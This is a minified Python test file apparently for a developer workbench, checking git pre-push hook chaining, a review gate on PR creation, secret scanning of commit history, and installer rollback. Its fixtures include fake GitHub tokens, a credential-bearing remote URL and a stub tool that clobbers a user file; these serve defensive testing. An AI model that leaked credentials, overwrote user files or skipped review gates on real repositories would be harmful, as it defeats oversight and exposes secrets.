 _x=g._Deadline(g.time.perf_counter()-10.0,1.0,deep=False);an=g.time.perf_counter();assert g._read_refs_pure_python(str(p),{},dl=_x)is None;assert g.time.perf_counter()-an<0.05
def test_r19_reg(tmp_path):
 tp=tmp_path;env=_env(tp);assert env['XDG_DATA_HOME']==str(tp/'.local/share');env['CODEX_HOME']=str(tp/'.codex');real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');cr_mod=_load_script('cr_r19',REPO/'bin'/'cross-review');arch_mod=_load_script('arch_r19',REPO/'bin'/'wb-archive-lab');wbs_mod=_load_script('wbs_r19',REPO/'bin'/'wb-status');wbrun_mod=_load_script('wbrun_r19',REPO/'bin'/'wb-run');bare=tp/'b19.git';repo=tp/'code'/'p19';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/'.gitattributes').write_text('vendor/custom_builder -diff\n');(repo/'vendor').mkdir();(repo/'vendor'/'custom_builder').write_text("print('BUILDER_V1')\n");os.chmod(repo/'vendor'/'custom_builder',420);_gac(repo,env,'init','.');_push_seed(repo,env,'main');stale_hd=repo/'.git/hooks';assert not(stale_hd/'pre-push').exists();_stub(stale_hd/'pre-push.wb-chained',"#!/bin/sh\necho 'STALE_BACKUP_EXECUTED' >&2\nexit 1\n");assert _rc0([pp_bin,'install','--repo',str(repo),'--preserve-local-hooks'],env);(repo/'vendor'/'custom_builder').write_text("print('BUILDER_V2_EXPOSED')\n");os.chmod(repo/'vendor'/'custom_builder',420);_gac(repo,env,'update custom_builder','vendor/custom_builder');_l19,db19=cr_mod.read_diff(str(repo),'origin/main...HEAD');assert "+print('BUILDER_V2_EXPOSED')" in db19;_stub_cdx_ok(tp);assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);r_p19=_run_t([real_git,'-C',str(repo),'push','origin','main'],env);assert r_p19.returncode==0 and 'STALE_BACKUP_EXECUTED' not in r_p19.stderr;assert _rc0([pp_bin,'uninstall','--repo',str(repo)],env);assert not(stale_hd/'pre-push').exists()and(stale_hd/'pre-push.wb-chained').is_file();wt_over_hd=tp/'wt-override-hooks';wt_over_hd.mkdir();_g(real_git,repo,env,'config','extensions.worktreeConfig','true');_g(real_git,repo,env,'config','--worktree','core.hooksPath',str(wt_over_hd));r_wt_ov=_run_t([pp_bin,'install','--repo',str(repo),'--preserve-local-hooks'],env);assert r_wt_ov.returncode!=0;assert not(stale_hd/'pre-push').exists();assert not(stale_hd/'.wb-preserved-hookspath.json').exists();_g(real_git,repo,env,'config','--worktree','--unset','core.hooksPath');_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','HEAD:refs/heads/origin/main');(repo/'b2.rs').write_text('pub fn b2() {}\n');_gac(repo,env,'advance main','b2.rs');_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','main');_g(real_git,repo,env,'fetch','-q','origin');_g(real_git,repo,env,'checkout','-q','-b','feat-ghmb','origin/main');(repo/'f.rs').write_text('pub fn f() {}\n');_gac(repo,env,'feat','f.rs');_push_seed(repo,env,'feat-ghmb');_g(real_git,repo,env,'config','branch.feat-ghmb.gh-merge-base','origin/main');assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','refs/remotes/origin/main...HEAD'],env);rg_ghmb_bad=_run_t([rg_sh],env,input=json.dumps({'session_id':'s19','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --title t'}}));assert 'deny' in rg_ghmb_bad.stdout;assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','refs/remotes/origin/origin/main...HEAD'],env);rg_ghmb_ok=_run_t([rg_sh],env,input=json.dumps({'session_id':'s19','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --title t'}}));assert rg_ghmb_ok.returncode==0 and rg_ghmb_ok.stdout=='';s19=tp/'s19';s19.mkdir();f19=s19/'note.txt';f19.write_text('AAAA\n');d19=tp/'vault/Plans'/'d19'
 def _same_size_rewrite():
  st_b=f19.stat()
  with open(f19,'r+b')as wf:wf.seek(0);wf.write(b'BBBB\n');wf.flush()
  os.utime(f19,ns=(st_b.st_atime_ns,st_b.st_mtime_ns))
 old_va,old_h,old_st=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp/'vault'),str(tp),str(tp/'st19'))
 try:rc_rw=arch_mod.main([str(s19),str(d19)],_before_publish_hook=_same_size_rewrite)
 finally:
  if old_va is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=old_va
  if old_h is not None:os.environ['HOME']=old_h
  if old_st is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st
 assert rc_rw==2 and(not d19.exists());ext_sk_dir=tp/'ext-orca-target';ext_sk_dir.mkdir();(ext_sk_dir/'SKILL.md').write_text('EXTERNAL_UNTOUCHED\n');sym_oh=tp/'sym-orca-home';(sym_oh/'.agents/skills').mkdir(parents=True);(sym_oh/'.agents/skills'/'orca-cli').symlink_to(ext_sk_dir);ob19=tp/'ob19';ob19.mkdir();_stub(ob19/'orca',NL.join(['#!/usr/bin/env python3','import os, sys','from pathlib import Path',"if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills 1.0'); sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    (Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli' / 'SKILL.md').write_text('CLOBBERED\\n', encoding='utf-8')",'    sys.exit(1)','sys.exit(0)','']));r_sym_orca=_run_t([str(REPO/'install.sh')],dict(_env(sym_oh),CODEX_HOME=str(sym_oh/'.codex'),PATH=f"{ob19}:{env['PATH']}"));assert r_sym_orca.returncode!=0;assert(ext_sk_dir/'SKILL.md').read_text()=='EXTERNAL_UNTOUCHED\n';many_gd19=tp/'many-refs19';hd19=many_gd19/'refs'/'heads';hd19.mkdir(parents=True);(many_gd19/'HEAD').write_text('ref: refs/heads/b0\n')
 for idx_r in range(2000):(hd19/f'b{idx_r}').write_text('b'*40+'\n')
 exp_dl19=wbs_mod._Deadline(wbs_mod.time.perf_counter()-10.0,1.0,deep=False);t_cr0=wbs_mod.time.perf_counter();assert wbs_mod._collect_common_refs(str(many_gd19),0.05,{},None,dl=exp_dl19,skip_pure_python=True)is None;assert wbs_mod.time.perf_counter()-t_cr0<0.02;no_nl_log=tp/'no-newline-adapter.log';no_nl_json='{"event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","driver":"llvmpipe","driver_info":"Mesa"}';no_nl_log.write_text('starting renderer...\n'+no_nl_json);streamed_lns=list(wbrun_mod._iter_log_lines(str(no_nl_log)));assert streamed_lns==['starting renderer...',no_nl_json];recs_nonl=wbrun_mod.extract_selected_adapter_records_from_lines(streamed_lns);ok_nonl,_=wbrun_mod.verify_adapter_records('bevy-lavapipe',recs_nonl);assert ok_nonl
def test_r20_reg(tmp_path):
 tp=tmp_path;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,'cross-review');pp_bin=_lbin(tp,'wb-git-pre-push');rg_sh=str(tp/'.local/share/factorio-workbench/hooks'/'review-gate.sh');wbs_bin=_lbin(tp,'wb-status');cr_mod=_load_script('cr_r20',REPO/'bin'/'cross-review');arch_mod=_load_script('arch_r20',REPO/'bin'/'wb-archive-lab');wbrun_mod=_load_script('wbrun_r20',REPO/'bin'/'wb-run');inst_mod=_load_script('inst_r20',REPO/'install.py');bare=tp/'b20.git';repo=tp/'code'/'p20';repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,'init','-q','-b','main',str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/'build.so').write_text('# non-exec sh build.so v1\necho v1\n');os.chmod(repo/'build.so',420);_gac(repo,env,'init','.');_push_seed(repo,env,'main');(repo/'build.so').write_text('# non-exec sh build.so v2\necho NON_EXEC_SO_SCRIPT_V2\n');os.chmod(repo/'build.so',420);_gac(repo,env,'update 100644 build.so','build.so');_l20,db20=cr_mod.read_diff(str(repo),'origin/main...HEAD');assert '+echo NON_EXEC_SO_SCRIPT_V2' in db20;u20_h=tp/'u20-h';u20_e=dict(_env(u20_h),CODEX_HOME=str(u20_h/'.codex'));assert _rc0([str(REPO/'install.sh')],u20_e);u20_pp=str(u20_h/'.local/bin'/'wb-git-pre-push');r_none=u20_h/'code'/'registered-none-repo';r_none.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,'init','-q','-b','main',str(r_none)],u20_e);cust_hd=tp/'cust-none-hd';cust_hd.mkdir();_stub(cust_hd/'pre-push.wb-chained','#!/bin/sh\necho STALE\nexit 1\n');_g(real_git,r_none,u20_e,'config','--local','core.hooksPath',str(cust_hd));assert _rc0([u20_pp,'install','--repo',str(r_none)],u20_e);(cust_hd/'pre-push').unlink();assert _rc0([str(REPO/'install.sh'),'uninstall'],u20_e);assert not(cust_hd/'pre-push').exists()and(cust_hd/'pre-push.wb-chained').is_file();nbsp_br='feat\xa0nbsp';_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','origin','main');_g(real_git,repo,env,'checkout','-q','-b',nbsp_br);(repo/'u1.rs').write_text('pub fn u1() {}\n');_gac(repo,env,'u1','u1.rs');(repo/'u2.rs').write_text('pub fn u2() {}\n');_gac(repo,env,'unreviewed remote u2','u2.rs');_g(real_git,str(repo),dict(env,REVIEW_SKIP='seed'),'push','-q','-u','origin',nbsp_br);_g(real_git,repo,env,'reset','-q','--hard','HEAD~1');_stub_cdx_ok(tp);assert _rc0([cr_bin,'--reviewer','codex','--kind','code','--goal','g','--repo',str(repo),'--diff','origin/main...HEAD'],env);rg_nbsp=_run_t([rg_sh],env,input=json.dumps({'session_id':'s20','cwd':str(repo),'tool_name':'Bash','tool_input':{'command':'gh pr create --base main --title t'}}));assert 'deny' in rg_nbsp.stdout;s20=tp/'s20-lab';s20_new=tp/'s20-new';s20_old=tp/'s20-displaced';s20.mkdir();s20_new.mkdir();(s20/'v1.txt').write_text('OLD_LAB\n');(s20_new/'v2.txt').write_text('NEW_LAB\n');d20=tp/'vault/Plans'/'d20'
 def _replace_src_root():
  os.rename(s20,s20_old);os.rename(s20_new,s20)
 old_va,old_h,old_st=(os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'));os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE']=(str(tp/'vault'),str(tp),str(tp/'st20'))
 try:rc_rep=arch_mod.main([str(s20),str(d20)],_before_publish_hook=_replace_src_root)
 finally:
  if old_va is None:os.environ.pop('VAULT_DIR',None)
  else:os.environ['VAULT_DIR']=old_va
  if old_h is not None:os.environ['HOME']=old_h
  if old_st is None:os.environ.pop('FACTORIO_WB_STATE',None)
  else:os.environ['FACTORIO_WB_STATE']=old_st
 assert rc_rep==2 and(not d20.exists());c20_h=tp/'c20-home';(c20_h/'.codex').mkdir(parents=True);c20_ag=c20_h/'.codex'/'AGENTS.md';c20_ag.write_text('# Original User Rules\n');old_h20,old_ch20,old_xd20=(os.environ.get('HOME'),os.environ.get('CODEX_HOME'),os.environ.get('XDG_DATA_HOME'));os.environ['HOME'],os.environ['CODEX_HOME'],os.environ['XDG_DATA_HOME']=(str(c20_h),str(c20_h/'.codex'),str(c20_h/'.local/share'))
 try:r20_args=inst_mod.argparse.Namespace(dry_run=False,symlink=False,harnesses='antigravity,codex',systemd=False,check_after=False,tx_id='');rc_c20=inst_mod.run_install_with_rollback(r20_args,_before_replace_hook=lambda p:p.write_text(p.read_text()+'CONCURRENT_USER_EDIT_DURING_STAGE\n')if os.path.abspath(str(p))==os.path.abspath(str(c20_ag))else None)
 finally:
  if old_h20 is not None:os.environ['HOME']=old_h20
  if old_ch20 is None:os.environ.pop('CODEX_HOME',None)
  else:os.environ['CODEX_HOME']=old_ch20
  if old_xd20 is None:os.environ.pop('XDG_DATA_HOME',None)
  else:os.environ['XDG_DATA_HOME']=old_xd20
 assert rc_c20!=0;assert 'CONCURRENT_USER_EDIT_DURING_STAGE' in c20_ag.read_text();same_line_recs=wbrun_mod.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } -> fallback AdapterInfo { name: "llvmpipe", device_type: Cpu, backend: Vulkan }']);ok_sl,_=wbrun_mod.verify_adapter_records('bevy-vulkan',same_line_recs);assert not ok_sl;det_wt=tp/'det-dirty-wt';_g(real_git,repo,env,'worktree','add','-q','--detach',str(det_wt),'HEAD');(det_wt/'untracked_dirty.rs').write_text('fn u() {}\n');cards_f=tp/'.local/share/factorio-workbench/state'/'wt'/'cards.json';cards_f.parent.mkdir(parents=True,exist_ok=True);cards_f.write_text(json.dumps({'det-dirty':{'path':str(det_wt)}}));r_wbs_det=_run_t([wbs_bin],env);det_ln=next((ln for ln in r_wbs_det.stdout.splitlines()if 'det-dirty' in ln),'');assert '[detached]' in det_ln and '1 dirty' in det_ln
def test_r21_reg(tmp_path:Path):
 c=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbvault as _wbvault;a=_ec(c);d=REAL_GIT;_inst_ok(a);k=_lbin(c,"cross-review");h=_lbin(c,"wb-git-pre-push");o=_lbin(c,"wb-memory");ao=_lbin(c,"wb-status");am=str(c/".local/share/factorio-workbench/hooks"/"review-gate.sh");_y=_load_script("arch_r21",REPO/"bin"/"wb-archive-lab");l=_load_script("wbrun_r21",REPO/"bin"/"wb-run");_z=_load_script("inst_r21",REPO/"install.py");j=c/"b21.git";b=c/"code"/"p21";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(j,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,j,a);(b/".githooks").mkdir();_stub(b/".githooks"/"pre-push","#!/bin/sh\necho 'TRACKED_GITHOOKS_RAN' >&2\nexit 1\n");_gac(b,a,"init tracked githooks",".");_push_seed(b,a,"main");_g(d,b,a,"config","--local","core.hooksPath",".githooks");assert _rc0([h,"install","--repo",str(b)],a);_d=_run_t([d,"-C",str(b),"status","--porcelain","--untracked-files=all"],a).stdout;assert _d=="";(b/"lib.rs").write_text("pub fn ok() -> i32 { 1 }\n");_gac(b,a,"add lib.rs","lib.rs");_stub_cdx_ok(c);assert _rc0([k,"--reviewer","codex","--kind","code","--goal","g","--repo",str(b),"--diff","origin/main...HEAD"],a);q=_run_t([d,"-C",str(b),"push","origin","main"],a);assert q.returncode!=0 and "TRACKED_GITHOOKS_RAN" in q.stderr;assert _rc0([h,"uninstall","--repo",str(b)],a);assert _run_t([d,"-C",str(b),"config","--local","--get","core.hooksPath"],a).stdout.strip()==".githooks";_g(d,b,a,"config","--local","--unset","core.hooksPath");f=c/"ext-enforcing-hooks";f.mkdir();_stub(f/"pre-push","#!/bin/sh\necho 'MUST_NOT_SILENTLY_VANISH' >&2\nexit 1\n");_g(d,b,a,"config","--local","core.hooksPath",str(f));assert _rc0([h,"install","--repo",str(b)],a);assert(f/"pre-push.wb-chained").is_file();(f/"pre-push.wb-chained").unlink();r=_run_t([d,"-C",str(b),"push","origin","main"],a);assert r.returncode!=0 and "pre-push.wb-chained" in r.stderr;s=_run_t([h,"uninstall","--repo",str(b)],a);assert s.returncode!=0 and "pre-push.wb-chained" in s.stderr;assert(f/"pre-push").is_file();_stub(f/"pre-push.wb-chained","#!/bin/sh\nexit 0\n");assert _rc0([h,"uninstall","--repo",str(b)],a);_g(d,b,a,"config","--local","--unset","core.hooksPath");t=c/"b21-pushdest.git";_run_ok([d,"clone","-q","--bare",str(j),str(t)],a);_g(d,str(b),dict(a,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(d,b,a,"checkout","-q","-b","feat-pushurl")
 (b/"p1.rs").write_text("pub fn p1() {}\n");_gac(b,a,"p1","p1.rs");_push_seed(b,a,"feat-pushurl");_g(d,b,a,"remote","set-url","--push","origin",str(t));(b/"p2.rs").write_text("pub fn p2_unreviewed() {}\n");_gac(b,a,"p2 on pushurl","p2.rs");_g(d,str(b),dict(a,REVIEW_SKIP="seed"),"push","-q","origin","feat-pushurl");_g(d,b,a,"reset","-q","--hard","HEAD~1");assert _rc0([k,"--reviewer","codex","--kind","code","--goal","g","--repo",str(b),"--diff","origin/main...HEAD"],a);ag=_run_t([am],a,input=json.dumps({"session_id":"s21","cwd":str(b),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in ag.stdout;_g(d,b,a,"remote","set-url","--push","origin",str(j));sec_hist_tok="ghp_"+("H"*36);(b/"leak.txt").write_text(f"token={sec_hist_tok}\n");_gac(b,a,"accidental secret commit","leak.txt");_g(d,b,a,"rm","-q","leak.txt");(b/"clean_after.rs").write_text("pub fn clean() {}\n");_gac(b,a,"remove secret file without squashing","clean_after.rs");_s=_run_t([k,"--reviewer","codex","--kind","code","--goal","g","--repo",str(b),"--diff","origin/main...HEAD"],a);assert _s.returncode==3;assert _run_c([d,"-C",str(b),"push","origin","HEAD:main"],a).returncode!=0;s21=c/"s21-lab";s21.mkdir();(s21/"a.txt").write_text("A\n");i=c/"vault/Plans"/"d21";u,v,w=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(c/"vault"),str(c),str(c/"st21")
 try:al=_y.main([str(s21),str(i)],_during_final_recheck_hook=lambda:(s21/"sneaky_tail.txt").write_text("TAIL\n"))
 finally:
  if u is None:os.environ.pop("VAULT_DIR",None)
  else:os.environ["VAULT_DIR"]=u
  if v is not None:os.environ["HOME"]=v
  if w is None:os.environ.pop("FACTORIO_WB_STATE",None)
  else:os.environ["FACTORIO_WB_STATE"]=w
 assert al==2 and not i.exists();m=c/"vault/Projects";m.mkdir(parents=True,exist_ok=True);vp21=m/"MidStageTopic.md";vp21.write_text("# MidStageTopic\n## Next session (start here)\n- **2026-12-26 | New**\n- **2026-12-20 | Old**\n");ah,_=_wbvault.compact_project(str(c/"vault"),"MidStageTopic",_mid_source_stage_hook=lambda:vp21.write_text(vp21.read_text()+"\nUSER_SAVED_IN_EDITOR\n"),);assert ah==4 and "USER_SAVED_IN_EDITOR" in vp21.read_text();g=c/"existing-real-skill-dir";g.mkdir();(g/"user_file.md").write_text("PRESERVED_DIR_CHILD\n");x=c/"link-src-dir";x.mkdir();y=os.environ.get("WB_SIMULATE_WRITE_FAIL");os.environ["WB_SIMULATE_WRITE_FAIL"]="symlink_swap"
 try:
  try:_z._place(x,g,symlink=True,executable=False,dry=False);assert False
  except OSError:pass
 finally:
  if y is None:os.environ.pop("WB_SIMULATE_WRITE_FAIL",None)
  else:os.environ["WB_SIMULATE_WRITE_FAIL"]=y
 assert g.is_dir()and not g.is_symlink();assert(g/"user_file.md").read_text()=="PRESERVED_DIR_CHILD\n";z=c/"long-adapter-line.log";_v=('INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } '+("x"*12000)+' fallback AdapterInfo { name: "llvmpipe", device_type: Cpu, backend: Vulkan }\n');z.write_text(_v);_w=l.extract_selected_adapter_records_from_lines(l._iter_log_lines_for_adapter(str(z)));ai,_=l.verify_adapter_records("bevy-vulkan",_w);assert not ai;e=c/"claude21";n=_re.sub(r"[^A-Za-z0-9]","-",str(b.resolve()));(e/n/"memory").mkdir(parents=True);(e/n/"memory"/"no_prov.md").write_text("---\nname: NoProv\ntype: user\n---\nNO_PROVENANCE_LEAK\n");ap=_run_t([o,"import","--apply","--claude-dir",str(e)],a);assert ap.returncode==0;mem_d21=c/".local/share/factorio-workbench/memory";aj="\n".join(p.read_text()for p in mem_d21.glob("*.md"))if mem_d21.is_dir()else "";assert "NO_PROVENANCE_LEAK" not in aj;ad=['{"type":"meta"}' for _ in range(54)]+[json.dumps({"cwd":str(c/"deleted-other-dir")})];(e/n/"late.jsonl").write_text("\n".join(ad)+"\n");an=_run_t([o,"import","--apply","--claude-dir",str(e)],a);assert an.returncode==0;_x="\n".join(p.read_text()for p in mem_d21.glob("*.md"))if mem_d21.is_dir()else "";assert "NO_PROVENANCE_LEAK" not in _x;_l=(REPO/"README.md").read_text();assert "wt rm my-feature" not in _l and "wb-rm-worktree my-feature" in _l;_o=m/"OversizedFast.md";_o.write_text("# OversizedFast\n"+("- line\n"*60000));ae=_wbvault.project_bloat_info(_o,max_sync_parse_bytes=262144);assert ae is not None and ae.get("lines_deferred")is True
def test_r22_reg(tmp_path:Path):
 tp=tmp_path;import re as _re;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");mem_bin=_lbin(tp,"wb-memory");ver_bin=_lbin(tp,"wb-verify");cr_mod=_load_script("cr_r22",REPO/"bin"/"cross-review");rg_mod=_load_script("rg_r22",REPO/"hooks"/"review-gate.py");wbrun_mod=_load_script("wbrun_r22",REPO/"bin"/"wb-run");bare=tp/"b22.git";repo=tp/"code"/"p22";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"a.rs").write_text("pub fn a() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"checkout","-q","-b","side-m");(repo/"side.rs").write_text("pub fn side() {}\n");_gac(repo,env,"side","side.rs");_g(real_git,repo,env,"checkout","-q","main");(repo/"main_c.rs").write_text("pub fn mc() {}\n");_gac(repo,env,"main c","main_c.rs");_g(real_git,repo,env,"merge","--no-ff","--no-commit","-q","side-m");merge_sec="ghp_"+("M"*36);(repo/"merge_only_secret.txt").write_text(f"k={merge_sec}\n");_gac(repo,env,"evil merge 1","merge_only_secret.txt");_g(real_git,repo,env,"checkout","-q","-b","side-m2","origin/main");(repo/"side2.rs").write_text("pub fn side2() {}\n");_gac(repo,env,"side 2","side2.rs");_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--no-ff","--no-commit","-q","side-m2");_g(real_git,repo,env,"rm","-q","merge_only_secret.txt");_g(real_git,repo,env,"commit","-q","-m","clean merge 2 removing secret");_stub_cdx_ok(tp);r_msec=_run_t([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);assert r_msec.returncode==3
 try:cr_mod.scan_commit_range_secrets(str(tp/"nonexistent-git-repo"),"a"*40,"b"*40);assert False
 except RuntimeError:pass
 _g(real_git,repo,env,"reset","-q","--hard","origin/main");b22_hd=tp/"b22-hooks";b22_hd.mkdir();_stub(b22_hd/"pre-push","#!/bin/sh\nexit 1\n");_g(real_git,repo,env,"config","--local","core.hooksPath",str(b22_hd));assert _rc0([pp_bin,"install","--repo",str(repo)],env);(b22_hd/"pre-push.wb-chained").unlink();r_reinst=_run_t([pp_bin,"install","--repo",str(repo)],env);assert r_reinst.returncode!=0;assert "# wb-chained-backup: pre-push.wb-chained" in(b22_hd/"pre-push").read_text();_stub(b22_hd/"pre-push.wb-chained","#!/bin/sh\nexit 0\n");assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");pre_wbh=repo/".git/wb-hooks";pre_wbh.mkdir(parents=True,exist_ok=True);(pre_wbh/"unrelated_note.txt").write_text("KEEP_USER_NOTE\n");(repo/".githooks").mkdir();_stub(repo/".githooks"/"pre-push","#!/bin/sh\necho 'PRIMARY_GITHOOK_V1' >&2\nexit 1\n");_gac(repo,env,"add githooks",".githooks");_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","origin","main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks");cfg_lock=repo/".git"/"config.lock";cfg_lock.write_text("locked\n");r_lck=_run_t([pp_bin,"install","--repo",str(repo)],env);cfg_lock.unlink();assert r_lck.returncode!=0;assert(pre_wbh/"unrelated_note.txt").read_text()=="KEEP_USER_NOTE\n";wt_inst=tp/"wt22-inst";wt_other=tp/"wt22-other";_g(real_git,repo,env,"worktree","add","-q","-b","b-inst",str(wt_inst),"main");_g(real_git,repo,env,"worktree","add","-q","-b","b-other",str(wt_other),"main");_stub(wt_other/".githooks"/"pre-push","#!/bin/sh\necho 'WT_OTHER_HOOK_RAN' >&2\nexit 1\n");_g(real_git,wt_other,env,"commit","-am","wt_other distinct hook","-q");assert _rc0([pp_bin,"install","--repo",str(wt_inst)],env);_g(real_git,repo,env,"worktree","remove","--force",str(wt_inst));assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(wt_other),"--diff","origin/main...HEAD"],env);r_wto_push=_run_t([real_git,"-C",str(wt_other),"push","origin","HEAD:main"],env);assert r_wto_push.returncode!=0 and "WT_OTHER_HOOK_RAN" in r_wto_push.stderr;assert _rc0([pp_bin,"uninstall","--repo",str(repo)],env);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");u22_h=tp/"u22-h";u22_e=dict(_env(u22_h),CODEX_HOME=str(u22_h/".codex"));assert _rc0([str(REPO/"install.sh")],u22_e);u22_pp=str(u22_h/".local/bin"/"wb-git-pre-push");r_wtc=u22_h/"code"/"wtc-p";r_wtc.parent.mkdir(parents=True,exist_ok=True);_run_ok([real_git,"init","-q","-b","main",str(r_wtc)],u22_e);_g(real_git,r_wtc,u22_e,"config","user.email","t@e.c");_g(real_git,r_wtc,u22_e,"config","user.name","T");(r_wtc/".githooks").mkdir();_stub(r_wtc/".githooks"/"pre-push","#!/bin/sh\nexit 0\n");_gac(r_wtc,u22_e,"init",".");_g(real_git,r_wtc,u22_e,"config","extensions.worktreeConfig","true");linked_wt22=tp/"linked-wt22";_g(real_git,r_wtc,u22_e,"worktree","add","-q","-b","l22",str(linked_wt22),"main")
 _g(real_git,linked_wt22,u22_e,"config","--worktree","core.hooksPath",".githooks");assert _rc0([u22_pp,"install","--repo",str(linked_wt22)],u22_e);assert _rc0([str(REPO/"install.sh"),"uninstall"],u22_e);restored_wt_hp=_run_t([real_git,"-C",str(linked_wt22),"config","--worktree","--get","core.hooksPath"],u22_e).stdout.strip();assert restored_wt_hp==".githooks";cred_repo=tp/"code"/"cred-p";_run_ok([real_git,"init","-q","-b","main",str(cred_repo)],env);_g(real_git,cred_repo,env,"config","user.email","t@e.c");_g(real_git,cred_repo,env,"config","user.name","T");(cred_repo/"x.rs").write_text("fn x() {}\n");_gac(cred_repo,env,"init",".");secret_url_tok="SUPER_SECRET_HTTPS_PAT_998877";_g(real_git,cred_repo,env,"remote","add","origin",f"https://oauth2:{secret_url_tok}@127.0.0.1:9/owner/repo.git");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(cred_repo),"--diff","EMPTY..HEAD"],env);orig_run=rg_mod.subprocess.run
 def _timeout_ls_remote(cmd,*a,**kw):
  if isinstance(cmd,list)and "ls-remote" in cmd:raise subprocess.TimeoutExpired(cmd,3.0)
  return orig_run(cmd,*a,**kw)
 rg_mod.subprocess.run=_timeout_ls_remote
 try:dec_cred=rg_mod.handle({"tool":"shell","session_id":"scred","cwd":str(cred_repo),"command":"gh pr create --title t"})
 finally:rg_mod.subprocess.run=orig_run
 assert dec_cred is not None and "timed out" in dec_cred["reason"]and secret_url_tok not in json.dumps(dec_cred)
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  c22=tp/"claude22";p22_slug=_re.sub(r"[^A-Za-z0-9]","-",str(repo.resolve()));(c22/p22_slug/"memory").mkdir(parents=True);(c22/p22_slug/"sessions-index.json").write_text(json.dumps({"originalPath":str(repo.resolve())}));unread_jl=c22/p22_slug/"unreadable.jsonl";unread_jl.write_text('{"cwd":"/other"}\n');os.chmod(unread_jl,0o000);(c22/p22_slug/"memory"/"unver.md").write_text("---\nname: U\ntype: user\n---\nUNREADABLE_SIBLING_LEAK\n")
  try:r_unr=_run_t([mem_bin,"import","--apply","--claude-dir",str(c22)],env)
  finally:os.chmod(unread_jl,0o600)
  assert r_unr.returncode==0;mem_d22=tp/".local/share/factorio-workbench/memory";all_m22="\n".join(p.read_text()for p in mem_d22.glob("*.md"))if mem_d22.is_dir()else "";assert "UNREADABLE_SIBLING_LEAK" not in all_m22
